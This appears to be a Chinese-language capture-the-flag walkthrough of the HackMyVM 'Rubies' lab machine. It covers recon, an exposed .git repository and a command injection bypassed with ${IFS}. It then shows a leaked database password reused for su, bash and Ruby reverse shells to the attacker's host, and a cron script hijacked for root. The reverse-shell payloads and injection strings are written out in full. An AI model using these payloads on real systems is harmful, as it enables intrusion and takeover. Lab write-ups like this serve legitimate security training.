---
date: 2025-02-28T11:18:57+08:00
title : 'HackMyVM-Rubies'
categories:
  - Target Machine
tags:
  - hackmyvm
---

```text
$ nmap -sVC -O 192.168.31.158 -p 22,80 -o nmapscan/nmap_tcp
Starting Nmap 7.95 ( https://nmap.org ) at 2025-02-27 22:18 EST
Nmap scan report for rubies (192.168.31.158)
Host is up (0.00077s latency).

PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 7.2p2 Ubuntu 4ubuntu2.10 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   2048 54:65:0b:7a:f3:5c:2f:1f:14:9e:bb:0e:44:0c:af:29 (RSA)
|   256 1f:5d:63:05:65:f7:cf:70:e4:0d:0a:45:80:77:50:2c (ECDSA)
|_  256 69:a2:0f:83:dc:19:f2:c1:72:9c:a3:f8:09:44:3e:36 (ED25519)
80/tcp open  http    Apache httpd 2.4.18 ((Ubuntu))
|_http-title: Cute Cat Only
|_http-server-header: Apache/2.4.18 (Ubuntu)
| http-git:
|   192.168.31.158:80/.git/
|     Git repository found!
|     Repository description: Unnamed repository; edit this file 'description' to name the...
|_    Last commit message: Why minnie?
MAC Address: 08:00:27:52:0B:75 (PCS Systemtechnik/Oracle VirtualBox virtual NIC)
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose
Running: Linux 3.X|4.X
OS CPE: cpe:/o:linux:linux_kernel:3 cpe:/o:linux:linux_kernel:4
OS details: Linux 3.2 - 4.14, Linux 3.8 - 3.16
Network Distance: 1 hop
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

$ gobuster dir -u http://192.168.31.158/ -w /usr/share/wordlists/seclists/Discovery/Web-Content/directory-list-2.3-medium.txt --random-agent -b 403,404 -x php,txt,html,zip
/index.php            (Status: 200) [Size: 742]
/uploads              (Status: 301) [Size: 318] [--> http://192.168.31.158/uploads/]
/bg                   (Status: 301) [Size: 313] [--> http://192.168.31.158/bg/]
/javascript           (Status: 301) [Size: 321] [--> http://192.168.31.158/javascript/]
/poems                (Status: 301) [Size: 316] [--> http://192.168.31.158/poems/]
```

上传功能目前被禁用，因为米妮把代码搞砸了，让我暂时给你提供一些可爱的诗--

点next会出现这个

```text
$ curl http://192.168.31.158/index.php?poem=../../../../../../../../etc/passwd

<html>
<head>
        <title>Cute Cat Only</title>
        <style>
        body{
                font-family: "Arial";
                text-align: center;
                background-image:url("bg/bg.gif");
        }
        .cute-img{
                width: 200px;
                height: 200px;
                border: white 4px solid;
        }
        </style>
</head>
<body>
        <h2>Cute Cat ONLY!</h2>
        <!-- Upload functionality is currently disabled because Minnie messed up the code, lemme provide you with cute poems for the time being -->
        <form method="get" action="">
                <input type="file" name="picture" disabled></input>
                <input type="submit" disabled></input><br><br><br>
        </form>
        <a href="index.php?poem=poem1">Next</a>
        <br><br>
        <pre>
                root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/usr/sbin/nologin
man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin
irc:x:39:39:ircd:/var/run/ircd:/usr/sbin/nologin
gnats:x:41:41:Gnats Bug-Reporting System (admin):/var/lib/gnats:/usr/sbin/nologin
nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
systemd-timesync:x:100:102:systemd Time Synchronization,,,:/run/systemd:/bin/false
systemd-network:x:101:103:systemd Network Management,,,:/run/systemd/netif:/bin/false
systemd-resolve:x:102:104:systemd Resolver,,,:/run/systemd/resolve:/bin/false
systemd-bus-proxy:x:103:105:systemd Bus Proxy,,,:/run/systemd:/bin/false
syslog:x:104:108::/home/syslog:/bin/false
_apt:x:105:65534::/nonexistent:/bin/false
lxd:x:106:65534::/var/lib/lxd/:/bin/false
mysql:x:107:111:MySQL Server,,,:/nonexistent:/bin/false
messagebus:x:108:112::/var/run/dbus:/bin/false
uuidd:x:109:113::/run/uuidd:/bin/false
dnsmasq:x:110:65534:dnsmasq,,,:/var/lib/misc:/bin/false
sshd:x:111:65534::/var/run/sshd:/usr/sbin/nologin
minnie:x:1001:1001::/home/minnie/:/usr/bin/irb
        </pre>
        <img class="cute-img" src="uploads/cat1.gif"/>
        <img class="cute-img" src="uploads/cat2.jpg" />
</body>

</html>

$ dirsearch -u http://192.168.31.158/ -w /usr/share/wordlists/seclists/Discovery/Web-Content/common.txt

[23:07:09] Starting:
[23:07:09] 200 -   92B  - /.git/config
[23:07:09] 200 -   23B  - /.git/HEAD
[23:07:09] 200 -  858B  - /.git/index
[23:07:10] 301 -  315B  - /.git  ->  http://192.168.31.158/.git/
[23:07:10] 301 -  313B  - /bg  ->  http://192.168.31.158/bg/
[23:07:10] 200 -  484B  - /.git/logs/
[23:07:12] 200 -  451B  - /index.php
[23:07:13] 301 -  321B  - /javascript  ->  http://192.168.31.158/javascript/
[23:07:16] 403 -  279B  - /server-status
[23:07:17] 301 -  318B  - /uploads  ->  http://192.168.31.158/uploads/

$ python2 GitHack.py http://192.168.31.158/.git/
[+] Download and parse index file ...
[+] bg/bg.gif
[+] index.php
[+] poems/poem1
[+] poems/poem2
[+] poems/poem3
[+] poems/poem4
[+] poems/poem5
[+] uploads/cat1.gif
[+] uploads/cat2.jpg
[OK] poems/poem1
[OK] poems/poem4
[OK] poems/poem5
[OK] poems/poem2
[OK] poems/poem3
[OK] index.php
[OK] uploads/cat2.jpg
[OK] uploads/cat1.gif
[OK] bg/bg.gif

$ cat index.php
<?php

if(isset($_GET['poem'])){
        $input = $_GET['poem'];
        if (strpos($input, ' ')){
                $output = "Rce detected";
        }else{
                $output = shell_exec("cat poems/".$input);
        }
}
?>

<html>
<head>
        <title>Cute Cat Only</title>
        <style>
        body{
                font-family: "Arial";
                text-align: center;
                background-image:url("bg/bg.gif");
        }
        .cute-img{
                width: 200px;
                height: 200px;
                border: white 4px solid;
        }
        </style>
</head>
<body>
        <h2>Cute Cat ONLY!</h2>
        <!-- Upload functionality is currently disabled because Minnie messed up the code, lemme provide you with cute poems for the time being -->
        <form method="get" action="">
                <input type="file" name="picture" disabled></input>
                <input type="submit" disabled></input><br><br><br>
        </form>
        <a href="index.php?poem=poem<?php echo rand(1,5)?>">Next</a>
        <br><br>
        <pre>
                <?php echo $output ?>
        </pre>
        <img class="cute-img" src="uploads/cat1.gif"/>
        <img class="cute-img" src="uploads/cat2.jpg" />
</body>

</html>

$ curl 'http://192.168.31.158/index.php?poem=poem1;id'
...
uid=33(www-data) gid=33(www-data) groups=33(www-data)
...

$ git clone https://kkgithub.com/BugScanTeam/GitHack.git
$ python2 GitHack.py http://192.168.31.158/.git/
[*] Check Depends
[+] Check depends end
[*] Set Paths
[*] Target Url: http://192.168.31.158/.git/
[*] Initialize Target
[*] Try to Clone straightly
[*] Clone
```

正克隆到 '/home/dingtom/tools/web/GitHack/dist/192.168.31.158'...

致命错误：仓库 'http://192.168.31.158/.git/' 未找到

```text
[-] Clone Error
[*] Try to Clone with Directory Listing
[*] http://192.168.31.158/.git/ is support Directory Listing
[*] Initialize Git
```

[!] Initialize Git Error: 提示： 使用 'master' 作为初始分支的名称。这个默认分支名称可能会更改。要在新仓库中

提示： 配置使用初始分支名，并消除这条警告，请执行：

提示：

```text
提示：  git config --global init.defaultBranch <名称>
```

提示：

提示： 除了 'master' 之外，通常选定的名字有 'main'、'trunk' 和 'development'。

提示： 可以通过以下命令重命名刚创建的分支：

提示：

```text
提示：  git branch -m <name>

[*] ?C=N;O=D
[*] ?C=M;O=A
[*] ?C=S;O=A
[*] ?C=D;O=A
[*] Try to clone with Cache
[*] Cache files
[*] packed-refs
[*] config
[*] HEAD
[*] COMMIT_EDITMSG
[*] ORIG_HEAD
[*] FETCH_HEAD
[*] refs/heads/master
[*] refs/remote/master
[*] index
[*] logs/HEAD
[*] logs/refs/heads/master
[*] Fetch Commit Objects
[*] objects/05/2a0cb4865e29bc03278105e0232b20173f933d
[*] objects/76/5138da32f1480061c7193092e552c08d6a6343
[*] objects/07/b8a39fdce5ed957f2d1c4561b93e21af2fb3a8
[*] objects/52/c6c638efb6ab6cd4ffa907cf228473c1fe4835
[*] objects/5f/cea8ad65564ecb4a474018c6f3e61a44f951b7
[*] objects/d3/3ca0debe8e62c42d5b5ad3e4b0a0e0bf5025c9
[*] objects/72/9aa0d1f370dca3258de181adab51187febe6e5
[*] objects/10/2a16533322535ac6dd9e2b1ea74d1c66840eb3
[*] objects/41/f0f2f48adc4505fe27cbaae35df798a2aa73e0
[*] objects/65/03d3568ed75fbf6f3f3e7cc834343f572b1d88
[*] objects/08/92073d7401e9ea5e48b25253565df50c2c2100
[*] objects/bf/ec9d42c7aa1ffce6979dc8f52927b5bfb4de85
[*] objects/39/bb4fb7fea38e89eae92ad14a2ca576693d7cd9
[*] objects/a3/ca7cd5d4faf0da51adb47d43f3c91a8e9c2b14
[*] objects/a4/1d2b6a1a67886eb0e7fd24e89383d47d404886
[*] objects/e8/08b269fe0e44bf7e73afb777f1abfb52782727
[*] objects/dd/f6d4bf9a3def9087ee73cb6b0a6208623a621d
[*] Fetch Commit Objects End
[*] logs/refs/remote/master
[*] logs/refs/stash
[*] refs/stash
[*] Valid Repository
[+] Valid Repository Success

[+] Clone Success. Dist File : /home/dingtom/tools/web/GitHack/dist/192.168.31.158

$ git checkout 07b8a39fd
```

注意：正在切换到 '07b8a39fd'。

您正处于分离头指针状态。您可以查看、做试验性的修改及提交，并且您可以在切换

回一个分支时，丢弃在此状态下所做的提交而不对分支造成影响。

如果您想要通过创建分支来保留在此状态下所做的提交，您可以通过在 switch 命令

中添加参数 -c 来实现（现在或稍后）。例如：

```text
  git switch -c <新分支名>
```

或者撤销此操作：

```text
  git switch -
```

通过将配置变量 advice.detachedHead 设置为 false 来关闭此建议

HEAD 目前位于 07b8a39 first commit

```text
$ cat index.php
<?php

if(isset($_GET['poem'])){
        $input = $_GET['poem'];
        if (strpos($input, ' ')){
                $output = "Rce detected";
        }else{
                $output = shell_exec("cat poems/".$input);
        }
}


// we dont need a login page dangit minnie! follow my orders pls
$servername = "localhost";
$username = "root";
$password = "jd92khn49w";

$conn = new mysqli($servername, $username, $password);

if ($conn->connect_error) {
  die("Connection failed: " . $conn->connect_error);
}

$login_username=$_POST['username'];
$login_password=$_POST['password'];

$sql = "SELECT * FROM users WHERE Username = '$login_username' AND Password = '$login_password' ";
$result = mysqli_query($con,$sql);

if(sqmli_num_rows($result)<1){i
        $_SESSION['login']=$user_id;
        header('Location: http://ch4rm.pw/dashboard');
}
else{
        $error = True;
}

?>

<html>
<head>
        <title>Cute Cat Only</title>
        <style>
        body{
                font-family: "Arial";
                text-align: center;
                background-image:url("bg/bg.gif");
        }
        .cute-img{
                width: 200px;
                height: 200px;
                border: white 4px solid;
        }
        </style>
</head>
<body>
        <h2>Cute Cat ONLY!</h2>
        <!-- Upload functionality is currently disabled because Minnie messed up the code, lemme provide you with cute poems for the time being -->
        <form method="get" action="">
                <input type="file" name="picture" disabled></input>
                <input type="submit" disabled></input><br><br><br>
        </form>
        <a href="index.php?poem=poem<?php echo rand(1,5)?>">Next</a>
        <br><br>
        <pre>
                <?php echo $output ?>
        </pre>
        <img class="cute-img" src="uploads/cat1.gif"/>
        <img class="cute-img" src="uploads/cat2.jpg" />
</body>

</html>
```

先在浏览器里面访问 http://192.168.31.158/index.php?poem=1;wget${IFS}192.168.31.187/2.php

```text
$ curl http://192.168.31.158/2.php
$ nc -lnvp 1234
listening on [any] 1234 ...
connect to [192.168.31.187] from (UNKNOWN) [192.168.31.158] 52722
SOCKET: Shell has connected! PID: 3133
id
uid=33(www-data) gid=33(www-data) groups=33(www-data)

www-data@rubies:/var/www/html$ cat /etc/passwd
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/usr/sbin/nologin
man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin
irc:x:39:39:ircd:/var/run/ircd:/usr/sbin/nologin
gnats:x:41:41:Gnats Bug-Reporting System (admin):/var/lib/gnats:/usr/sbin/nologin
nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
systemd-timesync:x:100:102:systemd Time Synchronization,,,:/run/systemd:/bin/false
systemd-network:x:101:103:systemd Network Management,,,:/run/systemd/netif:/bin/false
systemd-resolve:x:102:104:systemd Resolver,,,:/run/systemd/resolve:/bin/false
systemd-bus-proxy:x:103:105:systemd Bus Proxy,,,:/run/systemd:/bin/false
syslog:x:104:108::/home/syslog:/bin/false
_apt:x:105:65534::/nonexistent:/bin/false
lxd:x:106:65534::/var/lib/lxd/:/bin/false
mysql:x:107:111:MySQL Server,,,:/nonexistent:/bin/false
messagebus:x:108:112::/var/run/dbus:/bin/false
uuidd:x:109:113::/run/uuidd:/bin/false
dnsmasq:x:110:65534:dnsmasq,,,:/var/lib/misc:/bin/false
sshd:x:111:65534::/var/run/sshd:/usr/sbin/nologin
minnie:x:1001:1001::/home/minnie/:/usr/bin/irb

www-data@rubies:/var/www/html$ su minnie
Password: jd92khn49w
irb(main):001:0>
irb(main):002:0> `bash -c "bash -i >& /dev/tcp/192.168.31.187/4444 0>&1"`

$ nc -lnvp 4444
listening on [any] 4444 ...
connect to [192.168.31.187] from (UNKNOWN) [192.168.31.158] 57884
minnie@rubies:/var/www/html$ id
uid=1001(minnie) gid=1001(minnie) groups=1001(minnie)

minnie@rubies:/home/minnie$ cat user.txt
H0wc00l_i5_Byp@@s1n9

www-data@rubies:/var/www/html$ ./pspy64
2025/02/28 14:50:24 CMD: UID=0     PID=1      | /sbin/init
2025/02/28 14:51:01 CMD: UID=0     PID=3358   | /usr/bin/ruby /root/bundle.rb
2025/02/28 14:51:01 CMD: UID=0     PID=3357   | /bin/sh -c /usr/bin/ruby /root/bundle.rb
2025/02/28 14:51:01 CMD: UID=0     PID=3356   | /usr/sbin/CRON -f
2025/02/28 14:51:02 CMD: UID=0     PID=3360   | ruby /opt/cleaning/webserver_upload.rb

minnie@rubies:/home/minnie$ cat /opt/cleaning/webserver_upload.rb
cat /opt/cleaning/webserver_upload.rb
require "find"

Find.find("/var/www/html/uploads/") do |file|
  File.delete("#{file}") if file=~/\.php/
end

minnie@rubies:/opt/cleaning$ ls -la
total 12
drwxrwxr-x 2 root minnie 4096 Nov  2  2020 .
drwxr-xr-x 3 root root   4096 Nov  2  2020 ..
-rw-r--r-- 1 root root    108 Nov  2  2020 webserver_upload.rb

$ cat webserver_upload.rb
require 'socket'
s = Socket.new 2,1
s.connect Socket.sockaddr_in 6666, '192.168.31.187'
[0,1,2].each { |fd| syscall 33, s.fileno, fd }
exec '/bin/sh -i'

minnie@rubies:/opt/cleaning$ wget http://192.168.31.187/webserver_upload.rb

$ nc -lnvp 6666
listening on [any] 6666 ...
connect to [192.168.31.187] from (UNKNOWN) [192.168.31.158] 36324
/bin/sh: 0: can't access tty; job control turned off
# id
uid=0(root) gid=0(root) groups=0(root)

root@rubies:~# cat  ​root.txt
pyth0N>r00bi35
```

原页链接（显示文字与地址不同）

```text
http://192.168.31.158/index.php?poem=1;wget$%7bIFS%7d192.168.31.187/2.php
```
